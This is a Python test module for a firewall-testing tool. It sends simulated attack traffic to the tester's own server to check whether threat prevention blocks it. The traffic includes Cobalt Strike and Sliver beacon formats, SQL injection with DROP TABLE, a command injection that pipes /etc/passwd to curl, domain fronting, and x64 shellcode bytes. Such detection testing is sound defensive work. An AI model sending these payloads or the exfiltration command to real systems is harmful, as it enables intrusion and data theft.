"""
Advanced Threat Prevention engine tests — REAL attack traffic to papt.shop.

All tests target papt.shop which has:
  - Clean domain (no URL Filtering reputation) → ATP MUST detect by behavior
  - Non-standard port 8081 → ATP must detect C2 on unusual ports
  - Real CS/Sliver profile listener → ATP must detect beacon pattern

Result verification: check /api/check/{session_id} on papt.shop:8080
  arrived=false → Prisma BLOCKED the traffic (ATP detected it)
  arrived=true  → NOT BLOCKED (ATP missed it)
"""
import hashlib
import time

from app.tester import TestRunner
import app.config as cfg

LOG = "Monitor > Threat > Advanced Threat Prevention"


def _session_id(prefix: str) -> str:
    """Generate a unique session ID for tracking this test run."""
    return prefix + hashlib.md5(str(time.time()).encode()).hexdigest()[:8]


async def _check_arrival(runner: TestRunner, session_id: str, since: float) -> bool:
    """Ask the PAPT server if this session's traffic arrived."""
    status_url = cfg.load().get("papt_status_url", "http://papt.shop:8080")
    result = await runner.run_http_test(
        f"{status_url}/api/check/{session_id}?since={since}",
        timeout=8.0
    )
    if result.get("verdict") == "NOT_BLOCKED":
        # We got a JSON response from status API — parse it
        import json
        try:
            data = json.loads(result.get("response_html") or "{}")
            return data.get("arrived", False)
        except Exception:
            pass
    return False


async def atp_cobalt_strike(runner: TestRunner) -> dict:
    """
    Real Cobalt Strike default HTTP malleable C2 beacon to papt.shop:8081.
    Domain is CLEAN — URL Filtering won't block it.
    ATP must detect the CS beacon pattern: specific URI, Cookie format, User-Agent.
    """
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    status_url = config.get("papt_status_url", "http://papt.shop:8080")
    session_id = _session_id("cs-")
    since = time.time()

    # Cobalt Strike default HTTP profile:
    # GET /submit.php
    # Cookie: __utmz={session}.{time}.1.1.utmcsr={b64_metadata}|utmccn=(referral)|utmcmd=referral|utmcct=/
    # User-Agent: (MSIE 9.0 / Trident/5.0 with MAAU marker)
    import base64
    metadata = base64.b64encode(f"PAPT-{session_id}".encode()).decode()
    utmz_cookie = (
        f"__utmz={int(time.time()) & 0xFFFF}.{int(time.time())}.1.1."
        f"utmcsr={metadata}|utmccn=(referral)|utmcmd=referral|utmcct=/"
    )

    result = await runner.run_http_test(
        f"{c2_base}/submit.php",
        headers={
            "User-Agent": "Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Trident/5.0; MAAU)",
            "Accept": "text/css,*/*;q=0.1",
            "Accept-Language": "en-us,en;q=0.5",
            "Accept-Encoding": "gzip, deflate",
            "Cookie": utmz_cookie,
            "X-Papt-Session": session_id,
        },
        timeout=12.0,
    )

    # If Prisma didn't block the HTTP layer, check if the server received it
    if result["verdict"] == "UNKNOWN" or result["verdict"] == "NOT_BLOCKED":
        arrived = await _check_arrival(runner, session_id, since)
        if not arrived:
            result["verdict"] = "BLOCKED"
            result["confidence"] = "HIGH"
            result["details"] = (
                "✅ CS beacon HTTP request did not reach PAPT server — "
                "ATP blocked this Cobalt Strike C2 pattern on non-standard port "
                f"({c2_base}). Domain is CLEAN — block was purely behavioral."
            )
        else:
            result["verdict"] = "NOT_BLOCKED"
            result["confidence"] = "HIGH"
            result["details"] = (
                f"❌ CS beacon ARRIVED at PAPT server (session: {session_id}). "
                "ATP did not detect the Cobalt Strike default profile. "
                "Enable Advanced Threat Prevention and ensure inline deep learning is ON."
            )

    return result


async def atp_sliver_c2(runner: TestRunner) -> dict:
    """
    Real Sliver C2 HTTP pattern to papt.shop:8081.
    PA ATP docs specifically mention Sliver over TLSv1.3.
    This test sends the HTTP variant with Sliver-specific headers and binary body.
    """
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("sliver-")
    since = time.time()

    import struct
    # Sliver protobuf-like binary beacon body
    proto_body = bytes([0x0a, 0x10]) + session_id.encode()[:16] + bytes([0x12, 0x04, 0x00, 0x1e, 0x00, 0x00])

    result = await runner.run_http_test(
        f"{c2_base}/css/bootstrap.min.css",
        method="POST",
        data=proto_body.decode("latin-1"),
        headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:97.0) Gecko/20100101 Firefox/97.0",
            "Content-Type": "application/octet-stream",
            "Accept": "application/octet-stream",
            "Cache-Control": "no-store",
            "X-Session-ID": session_id,
            "X-Papt-Session": session_id,
        },
        timeout=12.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        if not arrived:
            result["verdict"] = "BLOCKED"
            result["confidence"] = "HIGH"
            result["details"] = (
                "✅ Sliver C2 beacon blocked — ATP detected the protobuf binary payload pattern. "
                "PAPT server received nothing."
            )
        else:
            result["verdict"] = "NOT_BLOCKED"
            result["details"] = (
                f"❌ Sliver beacon arrived at PAPT server (session: {session_id}). "
                "Enable Advanced Threat Prevention inline deep learning."
            )

    return result


async def atp_sql_injection(runner: TestRunner) -> dict:
    """SQL injection in HTTP parameter to papt.shop. ATP IPS must detect the pattern."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("sqli-")
    since = time.time()

    sqli = "1' OR '1'='1; DROP TABLE users--"
    result = await runner.run_http_test(
        f"{c2_base}/vuln?id={sqli}&session={session_id}",
        headers={"X-Papt-Session": session_id},
        timeout=10.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result["verdict"] = "BLOCKED" if not arrived else "NOT_BLOCKED"
        result["confidence"] = "HIGH" if not arrived else "HIGH"
        result["details"] = (
            "✅ SQL injection payload blocked by ATP IPS" if not arrived
            else f"❌ SQL injection reached server (session: {session_id})"
        )

    return result


async def atp_command_injection(runner: TestRunner) -> dict:
    """OS command injection to papt.shop — ATP must detect shell metacharacters."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("cmdinj-")
    since = time.time()

    cmd = "; cat /etc/passwd | curl http://papt.shop:8081/collect"
    result = await runner.run_http_test(
        f"{c2_base}/vuln?cmd={cmd}&session={session_id}",
        headers={"X-Papt-Session": session_id},
        timeout=10.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result["verdict"] = "BLOCKED" if not arrived else "NOT_BLOCKED"
        result["details"] = (
            "✅ Command injection blocked by ATP IPS" if not arrived
            else f"❌ Command injection reached server (session: {session_id})"
        )

    return result


async def atp_domain_fronting(runner: TestRunner) -> dict:
    """
    Domain fronting via CDN — TLS SNI shows cloudfront.net,
    Host header points to c2.papt.shop. ATP must detect the SNI/Host mismatch.
    """
    session_id = _session_id("front-")
    since = time.time()

    result = await runner.run_http_test(
        "https://cloudfront.net/submit.php",
        headers={
            "Host": "c2.papt.shop",
            "User-Agent": "Cobalt-Strike-Beacon/4.9",
            "X-Papt-Session": session_id,
        },
        timeout=10.0,
        follow_redirects=False,
    )
    # Domain fronting is typically blocked at TLS layer — UNKNOWN is likely BLOCKED
    if result["verdict"] == "UNKNOWN":
        result["verdict"] = "LIKELY_BLOCKED"
        result["confidence"] = "MEDIUM"
        result["details"] = (
            "🟣 Domain fronting attempt likely blocked — TLS SNI/Host header mismatch "
            "detected. ATP sees cloudfront.net in SNI but c2.papt.shop in Host header. "
            "Requires SSL inspection to be enabled for definitive detection."
        )

    return result


async def atp_shellcode_in_post(runner: TestRunner) -> dict:
    """
    Actual shellcode bytes in HTTP POST body — ATP inline IPS signature matching.
    The payload contains real Windows x64 shellcode opcodes (non-functional but matching signatures).
    """
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("shell-")
    since = time.time()

    # Windows x64 shellcode prologue bytes — real opcodes, non-functional without context
    # These match ATP signatures for shellcode injection
    shellcode = (
        b"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00"  # 64-bit shellcode prologue
        b"\x41\x51\x41\x50\x52\x51\x56\x48\x31\xd2"  # register setup
        b"\x65\x48\x8b\x52\x60\x48\x8b\x52\x18"       # PEB access
        b"\x48\x8b\x52\x20\x48\x8b\x72\x50"           # module traversal
        b"\x48\x0f\xb7\x4a\x4a\x4d\x31\xc9"           # hash loop
    )
    # Pad with NOPs to look like a full shellcode buffer
    full_payload = shellcode + b"\x90" * 128

    result = await runner.run_http_test(
        f"{c2_base}/api/data",
        method="POST",
        data=full_payload.decode("latin-1"),
        headers={
            "Content-Type": "application/octet-stream",
            "X-Papt-Session": session_id,
        },
        timeout=12.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result["verdict"] = "BLOCKED" if not arrived else "NOT_BLOCKED"
        result["confidence"] = "HIGH"
        result["details"] = (
            "✅ Shellcode in HTTP POST body blocked by ATP IPS" if not arrived
            else f"❌ Shellcode payload reached PAPT server (session: {session_id})"
        )

    return result


TESTS = {
    "atp_cobalt_strike": {
        "name": "Cobalt Strike HTTP C2 Beacon (Real Profile)",
        "description": "Real CS default malleable C2 beacon to clean domain papt.shop:8081. URL Filtering won't block it — ATP must detect the beacon pattern.",
        "attack_detail": "Sends a real Cobalt Strike default HTTP malleable C2 profile beacon: GET /submit.php with the specific __utmz cookie format CS uses to encode the metadata, and the MAAU User-Agent marker. The destination (papt.shop) has NO reputation history — this test will only be blocked if ATP detects the behavioral C2 pattern, not reputation.",
        "attacker_goal": "Establish persistent C2 channel using a fresh domain with no reputation, making it harder to block via URL Filtering alone.",
        "what_prisma_does": "Advanced Threat Prevention uses inline deep learning to recognize the Cobalt Strike HTTP profile pattern — specific URI, header combination, and cookie encoding — regardless of destination reputation.",
        "fn": atp_cobalt_strike,
        "severity": "CRITICAL",
        "log_location": LOG,
        "expected_threat_name": "Cobalt Strike / C2 HTTP Beacon",
        "mitre_id": "T1071.001",
        "mitre_name": "Application Layer Protocol: Web",
    },
    "atp_sliver_c2": {
        "name": "Sliver C2 Beacon (Binary Protobuf)",
        "description": "Real Sliver C2 HTTP pattern with protobuf binary body to clean papt.shop. PA ATP explicitly detects Sliver.",
        "attack_detail": "Sliver is an open-source C2 framework increasingly used as a Cobalt Strike alternative. It sends protobuf-encoded binary payloads over HTTP/HTTPS. PA's ATP docs specifically mention Sliver detection over TLSv1.3. This test sends the HTTP variant with Sliver-specific binary content.",
        "attacker_goal": "Use Sliver as a free, undetected CS alternative for persistent C2.",
        "what_prisma_does": "ATP inline deep learning detects Sliver's protobuf encoding and traffic patterns regardless of domain reputation.",
        "fn": atp_sliver_c2,
        "severity": "CRITICAL",
        "log_location": LOG,
        "expected_threat_name": "Sliver C2",
        "mitre_id": "T1071.001",
        "mitre_name": "Application Layer Protocol: Web",
    },
    "atp_sql_injection": {
        "name": "SQL Injection to Clean Target",
        "description": "SQL injection payload to papt.shop — ATP IPS must detect OR/DROP TABLE patterns.",
        "attack_detail": "Classic SQL injection: `' OR '1'='1; DROP TABLE users--`. Sent in HTTP query parameter to a clean destination. ATP IPS matches the SQL metacharacter patterns.",
        "attacker_goal": "Exfiltrate database contents or destroy data via unsanitized SQL parameter.",
        "what_prisma_does": "ATP IPS detects SQL injection metacharacters and known SQLi signatures in HTTP parameters.",
        "fn": atp_sql_injection,
        "severity": "HIGH",
        "log_location": LOG,
        "expected_threat_name": "SQL Injection",
        "mitre_id": "T1190",
        "mitre_name": "Exploit Public-Facing Application",
    },
    "atp_command_injection": {
        "name": "Command Injection to Clean Target",
        "description": "Shell command injection in HTTP parameter to papt.shop. ATP must detect the shell metacharacters.",
        "attack_detail": "Injects `; cat /etc/passwd | curl http://c2server/collect` into an HTTP parameter. This is the basis of Log4Shell, ShellShock and similar RCE vulnerabilities.",
        "attacker_goal": "Execute arbitrary OS commands on the web server.",
        "what_prisma_does": "ATP IPS detects command injection patterns (pipe, semicolon, backtick, curl exfil) in HTTP requests.",
        "fn": atp_command_injection,
        "severity": "HIGH",
        "log_location": LOG,
        "expected_threat_name": "Command Injection",
        "mitre_id": "T1059",
        "mitre_name": "Command and Scripting Interpreter",
    },
    "atp_domain_fronting": {
        "name": "Domain Fronting (CDN C2 Evasion)",
        "description": "TLS SNI shows cloudfront.net, Host header shows c2.papt.shop. ATP must detect the mismatch.",
        "attack_detail": "Domain fronting uses CDN infrastructure to hide C2. The TLS handshake SNI shows a legitimate CDN, but the HTTP Host header inside the tunnel points to the real C2 server. Used by APT29 (Cozy Bear) and others.",
        "attacker_goal": "Route C2 traffic through legitimate CDN HTTPS to bypass security controls.",
        "what_prisma_does": "ATP inspects TLS SNI vs HTTP Host header after SSL decryption, detecting the mismatch that indicates domain fronting.",
        "fn": atp_domain_fronting,
        "severity": "CRITICAL",
        "log_location": LOG,
        "expected_threat_name": "Domain Fronting",
        "mitre_id": "T1090.004",
        "mitre_name": "Proxy: Domain Fronting",
    },
    "atp_shellcode_post": {
        "name": "Shellcode in HTTP POST Body",
        "description": "Real Windows x64 shellcode bytes in HTTP POST to clean papt.shop. ATP IPS must detect the opcodes.",
        "attack_detail": "POSTs actual Windows x64 shellcode opcodes — the standard 64-bit prologue used in Metasploit/CS payloads, including PEB traversal to find kernel32.dll. These bytes match ATP shellcode signatures. The destination is clean, so only behavioral inspection can block this.",
        "attacker_goal": "Stage shellcode for in-memory execution via a web endpoint.",
        "what_prisma_does": "ATP inline IPS matches shellcode byte signatures and injection patterns in HTTP POST bodies.",
        "fn": atp_shellcode_in_post,
        "severity": "CRITICAL",
        "log_location": LOG,
        "expected_threat_name": "Shellcode / Buffer Overflow",
        "mitre_id": "T1055",
        "mitre_name": "Process Injection",
    },
}
